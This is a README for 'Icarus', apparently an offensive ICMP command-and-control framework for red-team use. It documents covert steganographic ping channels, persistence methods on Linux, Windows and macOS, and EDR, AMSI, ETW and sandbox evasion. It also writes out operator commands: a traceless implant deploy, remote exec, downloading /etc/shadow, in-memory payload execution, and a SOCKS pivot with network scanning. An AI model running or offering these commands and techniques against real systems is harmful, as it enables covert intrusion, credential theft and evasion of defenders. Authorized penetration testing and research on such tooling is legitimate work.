<p align="center">
  <img src="assets/icarus.png" alt="Icarus" width="700"/>
</p>

<p align="center">
  <img src="https://img.shields.io/badge/language-C-brightgreen?style=flat-square"/>
  <img src="https://img.shields.io/badge/version-2.0-green?style=flat-square"/>
  <img src="https://img.shields.io/badge/license-MIT-yellow?style=flat-square"/>
  <img src="https://img.shields.io/badge/protocol-ICMP-blue?style=flat-square"/>
</p>

<p align="center">
  <b>Full-spectrum ICMP C2 framework — steganographic covert channel, encrypted bidirectional shell, TCP tunneling, SOCKS5 proxy, multi-hop relay.</b><br>
  <sub>For authorized penetration testing and security research only.</sub>
</p>

---

## Overview

Icarus is a pure-ICMP command and control framework. All communications are hidden inside standard ICMP Echo Request/Reply packets — no TCP, no UDP, no DNS. The implant and console maintain a 1:1 request/reply ratio with 56-byte payloads, making traffic indistinguishable from normal pings to firewalls, NAT devices, and deep packet inspection engines.

Key properties:

- **Pure ICMP** -- no fallback protocol, no side channels, nothing but ping
- **Steganographic mode** -- data encoded in naturally variable ICMP fields (LSB-2 of timestamps), invisible to DPI
- **AES-256-GCM + X25519 ECDH** -- per-packet encryption with ephemeral key exchange and automatic session key rotation
- **Single-file implant** -- pure C, zero external dependencies at runtime
- **Cross-platform** -- Linux (x86_64, ARM, AARCH64, MIPS, i686), Windows (x64, x86), macOS
- **Polymorphic builds** -- every compiled binary has a unique hash

## Architecture

```
 ┌─────────────────────────────────────────────────────────────────┐
 │                        OPERATOR MACHINE                        │
 │                                                                │
 │   daedalus.py ──── ICMP Echo Request ────────────────────┐     │
 │       ▲                                                  │     │
 │       │                                                  ▼     │
 │       └──── ICMP Echo Reply ◄───────────────────── [ NGFW / DPI ]
 │                                                          │     │
 │   Modes:                                                 │     │
 │     fast  ── AES-256-GCM encrypted payload               │     │
 │     ghost ── LSB-2 steganography in variable fields      │     │
 └──────────────────────────────────────────────────────────┘     │
                                                                  │
                          Standard ICMP ping traffic              │
                          56-byte payloads, 1:1 ratio             │
                                                                  │
 ┌──────────────────────────────────────────────────────────────┐ │
 │                        TARGET MACHINE                        │ │
 │                                                              │ │
 │   icarus ◄─────────────────────────────────────────────────┘ │
 │     │                                                        │
 │     ├── Shell execution (exec, memexec)                      │
 │     ├── File transfer (upload, download)                     │
 │     ├── TCP tunnel ── 8 multiplexed channels via ICMP        │
 │     ├── SOCKS5 proxy ── full network pivot                   │
 │     ├── Multi-hop relay ── chain through multiple implants   │
 │     └── Self-destruct ── wipe persistence + binary + keys    │
 │                                                              │
 │   Persistence:                                               │
 │     Linux   ── hidden binary + cron @reboot                  │
 │     Windows ── COM CLSID hijack + OneDrive drop path         │
 └──────────────────────────────────────────────────────────────┘
```

## Features

### Covert Channel

- 56-byte ICMP payloads matching standard Linux `ping` size
- 1:1 Echo Request/Reply ratio -- NAT and stateful firewall transparent
- Kernel ICMP reply suppression -- implant crafts manual replies
- Decoy pings to 8.8.8.8, 1.1.1.1, 9.9.9.9 to blend with baseline traffic
- Fragmented stego -- data encoded in both payload LSBs and ICMP ID fields (10 B/pkt output, 8 B/pkt input)
- Jitter profiling -- Poisson lambda adapts to observed RTT, timing matches real ping patterns per-target
- All strings XOR-encoded at compile time -- nothing visible to `strings`

### Operating Modes

| Mode | Transport | Throughput | DPI Visibility |
|------|-----------|------------|----------------|
| **fast** | AES-256-GCM encrypted ICMP payload | ~10 B/s | Encrypted blob in ping (unusual under deep analysis) |
| **ghost** | LSB-2 steganography in ICMP fields | ~10-80 B/s (adaptive burst + fragmented stego) | Statistically indistinguishable from real pings |

### Crypto

- **PBKDF2-SHA256** -- 600,000 iterations for initial key derivation
- **AES-256-GCM** -- per-packet random salt + IV, authenticated encryption
- **X25519 ECDH** -- ephemeral key exchange, forward secrecy, nonce-based replay protection
- **Session key ratchet** -- SHA-256 based rotation every 256 packets
- **Memory hygiene** -- mlock on key pages (no swap), DPAPI sleep encryption on Windows, secure wipe after use

### Commands

| Verb | Description |
|------|-------------|
| `exec` | Execute command, receive chunked output |
| `upload` / `download` | Bidirectional file transfer |
| `memexec` | In-memory execution — memfd_create/shm_open (Linux), /dev/fd (macOS) |
| `tunnel` | TCP tunnel through ICMP (8 multiplexed channels) |
| `socks` | SOCKS5 proxy for full network pivot |
| `relay` | Multi-hop relay through chained implants |
| `sleep` / `wake` | Dormant mode toggle |
| `selfdestruct` | Wipe persistence, binary, keys, and exit |

### Evasion -- Linux

- **Double-fork daemonization** -- detaches from terminal, new session via setsid
- **Process masquerade** -- renames to `kworker/0:1`, `migration/0`, `ksoftirqd/0`
- **Self-delete** -- unlinks binary via `/proc/self/exe` after launch
- **Cron persistence** -- hidden path + `@reboot` entry
- **Decoy functions** -- fake PAM hijack, kernel memory read, netfilter hook, eBPF loader behind opaque predicates
- **Stealth exec** -- fork+pipe+execve with setsid (no popen parent-child trace)
- **In-memory exec** -- memfd_create with shm_open fallback, no disk artifact
- **Anti-debug** -- TracerPid check, ptrace self-attach, LD_PRELOAD detection, timing-based single-step detection
- **Sandbox scoring** -- CPU count, RAM, disk size, hashed analysis tool names, dormant on suspicious environment

### Evasion -- macOS

- **Double-fork daemonization** -- detaches from terminal, new session via setsid
- **Process masquerade** -- renames to `mdworker_shared`, `mds_stores`, `cfprefsd`, `trustd`
- **Self-delete** -- unlinks binary via `_NSGetExecutablePath` after launch
- **LaunchAgent persistence** -- `com.apple.sysmond.plist` in `~/Library/LaunchAgents`, RunAtLoad + KeepAlive
- **Gatekeeper bypass** -- removes `com.apple.quarantine` xattr after binary copy
- **In-memory exec** -- `/dev/fd` based execution with immediate unlink, no disk artifact
- **Stealth exec** -- fork+pipe+execve with setsid (no popen parent-child trace)
- **Anti-debug** -- `sysctl` P_TRACED flag detection + `PT_DENY_ATTACH`
- **DYLD_INSERT_LIBRARIES detection** -- macOS equivalent of LD_PRELOAD hook check
- **Timing-based anti-debug** -- single-step detection via `clock_gettime` delta measurement
- **DYLD_FRAMEWORK_PATH detection** -- catches framework injection by debuggers and analysis tools
- **Boot time heuristic** -- `kern.boottime` sysctl detects freshly spawned VMs/sandboxes (uptime < 2 min)
- **VM detection** -- `hw.model` sysctl check for VirtualBox/VMware/Parallels + physical CPU count
- **EDR detection** -- hashed process names for CrowdStrike Falcon, SentinelOne, Carbon Black, osquery, BlockBlock, LuLu, Santa
- **Sandbox scoring** -- CPU count, RAM, boot time, hashed analysis/EDR process names, dormant on suspicious environment
- **Clean self-destruct** -- removes LaunchAgent, restores ICMP sysctl, wipes keys, unlinks binary
- **Decoy functions** -- fake PAM hijack, kernel memory read, netfilter hook, eBPF loader behind opaque predicates

### Evasion -- Windows

- **Dynamic API resolution** -- PE export table walk with djb2 hashing, clean IAT
- **ntdll unhooking** -- SEC_IMAGE remap of clean `.text` from System32
- **Indirect syscalls** -- SSN extraction from clean ntdll + `syscall;ret` gadget in loaded ntdll, return address passes CIG validation
- **Hardware breakpoint AMSI/ETW bypass** -- VEH handler on DR0/DR1, patchless, invisible to integrity checks
- **Memory-patch fallback** -- `xor eax,eax; ret` via indirect syscall NtProtectVirtualMemory
- **DPAPI sleep encryption** -- CryptProtectMemory/CryptUnprotectMemory on session keys during sleep
- **Thread pool execution** -- listener runs in `TppWorkerThread` context, natural call stack under EDR inspection
- **COM CLSID hijack** -- silent persistence, no Sysmon Event 1, no command-line logging
- **Realistic drop path** -- `%LOCALAPPDATA%\Microsoft\OneDrive\OneDriveSync.exe`
- **Enhanced sandbox detection** -- VM driver artifacts, timing checks, registry VM keys, recent user activity heuristic
- **NtQueryInformationProcess** -- debugger detection via ProcessDebugPort
- **Ghost mode** -- full ICMP steganography support (same as Linux/macOS)
- **TCP tunnel + relay** -- 8-channel multiplexed tunnel and multi-hop relay via Winsock

## Build

Requirements: `gcc`, `libssl-dev`, `python3`. Cross-compilation requires the appropriate toolchain (`aarch64-linux-gnu-gcc`, `x86_64-w64-mingw32-gcc`, etc.).

```bash
cd implant

# Polymorphic build (recommended — unique binary each time)
python3 build.py                                # Linux x86_64
python3 build.py --arch aarch64                  # Linux ARM64
python3 build.py --arch arm                      # Linux ARMhf
python3 build.py --arch mips                     # Linux MIPS
python3 build.py --target windows                # Windows x64
python3 build.py --target windows --arch i686    # Windows x86
python3 build.py --all                           # All available targets

# Quick build
make            # Linux native, stripped
make debug      # With symbols
```

Console:

```bash
pip install cryptography
```

## Usage

### Implant

```
Usage: sudo ./icarus [-d] [-k <key>]

  -k <key>    Shared secret (if omitted, reads from stdin with no echo)
  -d          Debug mode (foreground, stderr output)
```

Deploy with no trace:

```bash
echo -n "mykey" | sudo ./icarus
```

### Console

```
Usage: sudo python3 daedalus.py <target> -k <key> [-m fast|ghost] <command> [args]
```

Examples:

```bash
# Shell
sudo python3 daedalus.py 10.0.0.5 -k mykey exec "id && uname -a"

# File transfer
sudo python3 daedalus.py 10.0.0.5 -k mykey download /etc/shadow ./shadow.txt
sudo python3 daedalus.py 10.0.0.5 -k mykey upload implant.elf /tmp/.update

# In-memory execution
sudo python3 daedalus.py 10.0.0.5 -k mykey memexec ./payload.elf

# TCP tunnel (SSH over ICMP)
sudo python3 daedalus.py 10.0.0.5 -k mykey tunnel 192.168.1.1:22 8022
ssh user@127.0.0.1 -p 8022

# SOCKS5 pivot
sudo python3 daedalus.py 10.0.0.5 -k mykey socks 1080
proxychains nmap -sT 192.168.1.0/24

# Multi-hop
sudo python3 daedalus.py 10.0.0.5 -k mykey relay 10.0.0.10

# Ghost mode (steganography)
sudo python3 daedalus.py 10.0.0.5 -k mykey -m ghost exec "whoami"

# Lifecycle
sudo python3 daedalus.py 10.0.0.5 -k mykey sleep
sudo python3 daedalus.py 10.0.0.5 -k mykey wake
sudo python3 daedalus.py 10.0.0.5 -k mykey selfdestruct
```

## Files

| File | Description |
|------|-------------|
| `implant/icarus.c` | Single-file C implant |
| `implant/build.py` | Polymorphic build system with multi-arch cross-compilation |
| `implant/Makefile` | Quick native build |
| `console/daedalus.py` | Python C2 console with interactive shell |

## Platforms

| Platform | Arch | Status |
|----------|------|--------|
| Linux | x86_64 | Full feature set |
| Linux | i686, ARM, AARCH64, MIPS, MIPSEL | Cross-compile ready |
| Windows | x64 | Full (EDR evasion, indirect syscalls, DPAPI, Ghost mode, tunnel) |
| Windows | x86 | Cross-compile ready |
| macOS | x86_64 / ARM64 | Full (LaunchAgent, Gatekeeper bypass, anti-analysis) |

## Legal

This tool is intended for authorized penetration testing, red team operations, and security research only. You are responsible for ensuring you have proper authorization before using this tool against any system. Unauthorized access to computer systems is illegal.

License: MIT
